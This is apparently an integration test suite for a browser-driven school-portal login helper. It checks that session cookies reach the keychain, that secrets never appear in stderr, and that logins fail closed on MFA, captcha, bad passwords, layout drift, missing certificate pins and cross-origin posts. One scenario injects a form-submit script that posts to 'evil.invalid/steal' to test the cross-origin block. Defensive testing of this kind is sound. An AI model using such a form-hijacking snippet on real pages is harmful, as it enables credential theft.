import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { X509Certificate } from "node:crypto";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import type { IncomingMessage, Server, ServerResponse } from "node:http";
import { createServer } from "node:https";
import { join } from "node:path";
import { credentialLoader } from "../src/credentials.ts";
import { securityKeychainAdapter } from "../src/keychain.ts";
import { runLoginHelper } from "../src/login-helper.ts";
import type { ReadAcl } from "../src/root-config.ts";
import { IsoTimestamp, readRuleEntry } from "../src/rules.ts";
import { testFolder } from "./support/test-folder.ts";

const passwordEnvVar = "COMPASS_LOGIN_PASSWORD";

type Scenario =
  | "happy"
  | "cross-origin-post"
  | "mfa"
  | "captcha"
  | "wrong-password"
  | "selector-drift";

const fixedClock = (): IsoTimestamp => {
  const parsed = IsoTimestamp.parse("2026-12-15T12:00:00.000Z");
  if (!parsed.ok) throw new Error(parsed.reason);
  return parsed.value;
};

const readOnlyAcl: ReadAcl = () =>
  Promise.resolve({
    ok: true,
    value: [
      { principal: "user:owner", action: "allow", permissions: ["read"] },
    ],
  });

const defaultSelectors = {
  usernameInput: "#username",
  passwordInput: "#password",
  submitButton: "#submit",
  postLoginMarker: "#portal-home",
  mfaMarker: "#mfa-challenge",
  captchaMarker: "#captcha-challenge",
  errorMarker: "#login-error",
};

function findChromiumBinary(): string {
  const envPath = process.env.CHROME_EXECUTABLE_PATH;
  const macChrome = join(
    "/",
    "Applications",
    "Google Chrome.app",
    "Contents",
    "MacOS",
    "Google Chrome",
  );
  const candidates = [
    ...(envPath === undefined ? [] : [envPath]),
    macChrome,
    join("/", "usr", "bin", "google-chrome"),
    join("/", "usr", "bin", "google-chrome-stable"),
    join("/", "usr", "bin", "chromium"),
    join("/", "usr", "bin", "chromium-browser"),
  ];
  for (const candidate of candidates) {
    if (existsSync(candidate)) return candidate;
  }
  throw new Error(
    "No Chromium binary found for integration tests. Repair: install Google Chrome or set CHROME_EXECUTABLE_PATH to a Chromium executable.",
  );
}

function readRequestBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
  });
}

function renderLoginForm(action: string, extraScript = ""): string {
  return `<!doctype html><html><body>
    <form method="POST" action="${action}">
      <input id="username" name="username" type="text" />
      <input id="password" name="password" type="password" />
      <button id="submit" type="submit">Sign in</button>
    </form>
    ${extraScript}
  </body></html>`;
}

let suiteRoot = "";
let chromeWrapperPath = "";
let server: Server | undefined;
let portalOriginText = "";
let spkiHash = "";
let activeScenario: Scenario = "happy";

beforeAll(async () => {
  const realChrome = findChromiumBinary();
  suiteRoot = testFolder("pw-integration-");
  const binDir = join(suiteRoot, "bin");
  mkdirSync(binDir, { recursive: true, mode: 0o700 });
  chromeWrapperPath = join(binDir, "chromium-wrapper");
  writeFileSync(
    chromeWrapperPath,
    `#!/bin/sh\nexec ${JSON.stringify(realChrome)} "$@"\n`,
  );
  chmodSync(chromeWrapperPath, 0o500);

  const keyPath = join(suiteRoot, "key.pem");
  const certPath = join(suiteRoot, "cert.pem");
  const opensslPath = join("/", "usr", "bin", "openssl");
  const gen = Bun.spawnSync([
    opensslPath,
    "req",
    "-x509",
    "-newkey",
    "rsa:2048",
    "-keyout",
    keyPath,
    "-out",
    certPath,
    "-days",
    "1",
    "-nodes",
    "-subj",
    "/CN=127.0.0.1",
  ]);
  if (gen.exitCode !== 0)
    throw new Error(`openssl failed: ${gen.stderr.toString()}`);

  const certPem = readFileSync(certPath);
  const keyPem = readFileSync(keyPath);
  const x509 = new X509Certificate(certPem);
  const der = x509.publicKey.export({ type: "spki", format: "der" });
  spkiHash = new Bun.CryptoHasher("sha256").update(der).digest("base64");

  server = createServer(
    { key: keyPem, cert: certPem },
    (req: IncomingMessage, res: ServerResponse) => {
      void handleRequest(req, res);
    },
  );
  await new Promise<void>((resolve) => {
    server?.listen(0, "127.0.0.1", resolve);
  });
  const address = server.address();
  if (address === null || typeof address === "string")
    throw new Error("Expected TCP loopback server address.");
  portalOriginText = `https://127.0.0.1:${String(address.port)}`;
});

afterAll(async () => {
  if (server !== undefined) {
    await new Promise<void>((resolve) => server?.close(() => resolve()));
  }
  if (suiteRoot.length > 0) rmSync(suiteRoot, { recursive: true, force: true });
});

function handlePostLogin(res: ServerResponse): void {
  switch (activeScenario) {
    case "happy":
      res.writeHead(302, {
        Location: "/portal",
        "Set-Cookie": [
          "cpsid_portal=golden_session_42; Path=/; HttpOnly; Secure",
          "tracker=third_party; Domain=evil.invalid; Path=/",
        ],
      });
      res.end();
      return;
    case "mfa":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="mfa-challenge">Enter OTP</div></body></html>',
      );
      return;
    case "captcha":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="captcha-challenge">Verify human</div></body></html>',
      );
      return;
    case "wrong-password":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="login-error">Invalid credentials</div><input id="password" type="password" /></body></html>',
      );
      return;
    case "selector-drift":
      res.writeHead(200, { "Content-Type": "text/html" });
      res.end(
        '<html><body><div id="unexpected-layout">Changed UI</div></body></html>',
      );
      return;
    case "cross-origin-post":
      res.writeHead(400);
      res.end("unexpected post");
      return;
    default: {
      const unhandled: never = activeScenario;
      throw new Error(`Unhandled scenario: ${String(unhandled)}`);
    }
  }
}

async function handleRequest(
  req: IncomingMessage,
  res: ServerResponse,
): Promise<void> {
  const url = req.url ?? "/";
  if (req.method === "GET" && url === "/login") {
    const extraScript =
      activeScenario === "cross-origin-post"
        ? `<script>
            document.querySelector("form").addEventListener("submit", (e) => {
              e.preventDefault();
              fetch("https://evil.invalid/steal", { method: "POST", body: "x" }).catch(() => {});
            });
          </script>`
        : "";
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end(renderLoginForm("/login", extraScript));
    return;
  }
  if (req.method === "POST" && url === "/login") {
    await readRequestBody(req);
    handlePostLogin(res);
    return;
  }
  if (req.method === "GET" && url === "/portal") {
    res.writeHead(200, { "Content-Type": "text/html" });
    res.end('<html><body><main id="portal-home">Welcome</main></body></html>');
    return;
  }
  res.writeHead(404);
  res.end("not found");
}

function setupCaseFixture(caseRoot: string): {
  readonly configPath: string;
  readonly ephemeralRoot: string;
  readonly fakeSecurityPath: string;
  readonly capturedKeychainPath: string;
} {
  const etcDir = join(caseRoot, "etc");
  const stateDir = join(caseRoot, "state");
  const ephemeralRoot = testFolder("cp-");
  mkdirSync(etcDir, { recursive: true, mode: 0o700 });
  mkdirSync(stateDir, { recursive: true, mode: 0o700 });
  chmodSync(ephemeralRoot, 0o700);

  const configPath = join(etcDir, "login.json");
  writeFileSync(
    configPath,
    `${JSON.stringify({
      portalOrigin: portalOriginText,
      loginPath: "/login",
      username: "parent@school.edu",
      chromiumExecutablePath: chromeWrapperPath,
      lockFilePath: join(stateDir, "helper.lock"),
      circuitBreakerPath: join(stateDir, "circuit.json"),
      timeoutMilliseconds: 20_000,
      selectors: defaultSelectors,
    })}\n`,
  );
  chmodSync(configPath, 0o400);

  const capturedKeychainPath = join(caseRoot, "keychain-stdin.txt");
  const fakeSecurityPath = join(caseRoot, "fake-security.sh");
  writeFileSync(
    fakeSecurityPath,
    `#!/bin/sh\ncat > ${JSON.stringify(capturedKeychainPath)}\nexit 0\n`,
  );
  chmodSync(fakeSecurityPath, 0o700);
  return { configPath, ephemeralRoot, fakeSecurityPath, capturedKeychainPath };
}

function assertExpectedExit(
  exitCode: number,
  expectedExit: number,
  stderrText: string,
): void {
  if (exitCode !== expectedExit) {
    throw new Error(
      `Expected exit ${String(expectedExit)}, received ${String(exitCode)}. Raw stderr:\n${stderrText}`,
    );
  }
  expect(exitCode, stderrText).toBe(expectedExit);
}

describe("Chromium loopback HTTPS integration", () => {
  test("mints session cookie, writes compass.session golden vector, wipes ephemeral profile, and prints 0 secret bytes", async () => {
    activeScenario = "happy";
    const caseRoot = join(suiteRoot, "case-happy");
    mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
    const fixture = setupCaseFixture(caseRoot);
    try {
      const stderrLines: string[] = [];
      const secretPassword = "very-secret-portal-password";
      const uid = process.getuid ? process.getuid() : 0;

      const exitCode = await runLoginHelper(["--login"], {
        configPath: fixture.configPath,
        expectedUid: uid,
        rootChainBoundary: suiteRoot,
        readAcl: readOnlyAcl,
        loadLoginCredentials: credentialLoader({
          [passwordEnvVar]: secretPassword,
        }),
        keychain: securityKeychainAdapter({
          executablePath: fixture.fakeSecurityPath,
        }),
        clock: fixedClock,
        writeStderr: (line) => {
          stderrLines.push(line);
          return Promise.resolve();
        },
        spkiAllowlist: [spkiHash],
        ephemeralRoot: fixture.ephemeralRoot,
        ...(process.platform === "linux"
          ? { disableSandboxForTest: true }
          : {}),
      });

      const stderrText = stderrLines.join("");
      assertExpectedExit(exitCode, 0, stderrText);
      expect(JSON.parse(stderrText.trim())).toEqual({
        outcome: "minted",
        code: null,
        repair: null,
      });
      expect(stderrText).not.toContain(secretPassword);
      expect(stderrText).not.toContain("golden_session_42");
      expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);

      const expectedEncoded = Buffer.from(
        "cpsid_portal=golden_session_42",
        "utf8",
      ).toString("base64");
      expect(readFileSync(fixture.capturedKeychainPath, "utf8")).toBe(
        `add-generic-password -U -s "compass.session" -a "${portalOriginText}" -w "b64:${expectedEncoded}"\n`,
      );
    } finally {
      rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
    }
  }, 30_000);

  test.each([
    [
      "cross-origin-post",
      true,
      4,
      "unexpected-origin",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["mfa", true, 4, "mfa-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    ["captcha", true, 4, "captcha-wall", "DOMAIN_COMPASS_LOGIN_HANDOFF"],
    [
      "wrong-password",
      true,
      4,
      "credentials-rejected",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    [
      "selector-drift",
      true,
      4,
      "selector-drift",
      "DOMAIN_COMPASS_LOGIN_HANDOFF",
    ],
    ["happy", false, 75, "tls-error", null],
  ] as const)(
    "fails closed on %s (spki=%s) with exit %d and outcome %s",
    async (
      scenario,
      includeSpki,
      expectedExit,
      expectedOutcome,
      expectedCode,
    ) => {
      activeScenario = scenario;
      const caseRoot = join(
        suiteRoot,
        `case-${scenario}-${includeSpki ? "spki" : "nospki"}`,
      );
      mkdirSync(caseRoot, { recursive: true, mode: 0o700 });
      const fixture = setupCaseFixture(caseRoot);
      try {
        const stderrLines: string[] = [];
        const secretPassword = "never-leak-this-password";
        const uid = process.getuid ? process.getuid() : 0;

        const exitCode = await runLoginHelper(["--login"], {
          configPath: fixture.configPath,
          expectedUid: uid,
          rootChainBoundary: suiteRoot,
          readAcl: readOnlyAcl,
          loadLoginCredentials: credentialLoader({
            [passwordEnvVar]: secretPassword,
          }),
          keychain: securityKeychainAdapter({
            executablePath: fixture.fakeSecurityPath,
          }),
          clock: fixedClock,
          writeStderr: (line) => {
            stderrLines.push(line);
            return Promise.resolve();
          },
          ...(includeSpki ? { spkiAllowlist: [spkiHash] } : {}),
          ephemeralRoot: fixture.ephemeralRoot,
          ...(process.platform === "linux"
            ? { disableSandboxForTest: true }
            : {}),
        });

        const stderrText = stderrLines.join("");
        assertExpectedExit(exitCode, expectedExit, stderrText);
        const parsed: unknown = JSON.parse(stderrText.trim());
        expect(parsed).toMatchObject({
          outcome: expectedOutcome,
          code: expectedCode,
        });
        if (scenario === "cross-origin-post") {
          expect(String(readRuleEntry(parsed, "repair"))).toContain(
            "Blocked cross-origin POST",
          );
        }
        expect(stderrText).not.toContain(secretPassword);
        expect(readdirSync(fixture.ephemeralRoot)).toEqual([]);
      } finally {
        rmSync(fixture.ephemeralRoot, { recursive: true, force: true });
      }
    },
    30_000,
  );
});
